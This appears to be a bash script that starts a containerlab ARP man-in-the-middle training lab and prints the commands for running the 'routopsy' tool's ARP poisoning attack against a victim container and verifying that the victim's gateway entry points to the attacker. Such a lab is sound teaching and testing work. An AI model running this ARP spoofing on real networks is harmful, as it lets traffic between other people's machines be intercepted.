#!/usr/bin/env bash
# Deploy the ARP MITM lab. The attacker node uses the routopsy image (build it
# first:
#   docker build -t routopsy -f ../../../routopsy-toolkit/Dockerfile ../../../routopsy-toolkit
# ).
set -euo pipefail
cd "$(dirname "$0")"

sudo containerlab deploy -t arp.clab.yml

cat <<'EOF'

Lab up. victim 192.168.60.10 and gateway 192.168.60.1 share the L2 segment with
the attacker (192.168.60.66); a server (192.168.70.10) sits behind the gateway.

  # Generate some victim traffic to the server (background), then attack:
  sudo docker exec -d clab-routopsyarp-victim ping -i1 192.168.70.10

  # Starting ARP entry for the gateway on the victim (real gateway MAC):
  sudo docker exec clab-routopsyarp-victim ip neigh show 192.168.60.1

  # ARP MITM + visibility report from the attacker:
  sudo docker exec clab-routopsyarp-attacker \
    routopsy --arp-mitm --arp-victim 192.168.60.10 --arp-gateway 192.168.60.1 \
             --interface eth1 --scan-timeout 15 --report /tmp/arp-report.html

  # The victim's gateway ARP entry now points at the ATTACKER's MAC:
  sudo docker exec clab-routopsyarp-victim ip neigh show 192.168.60.1
  sudo docker exec clab-routopsyarp-attacker cat /sys/class/net/eth1/address

  # The report lists the server (192.168.70.10) as a reachable peer of the victim.
  sudo docker cp clab-routopsyarp-attacker:/tmp/arp-report.html ./arp-report.html

Tear down with ./destroy.sh
EOF
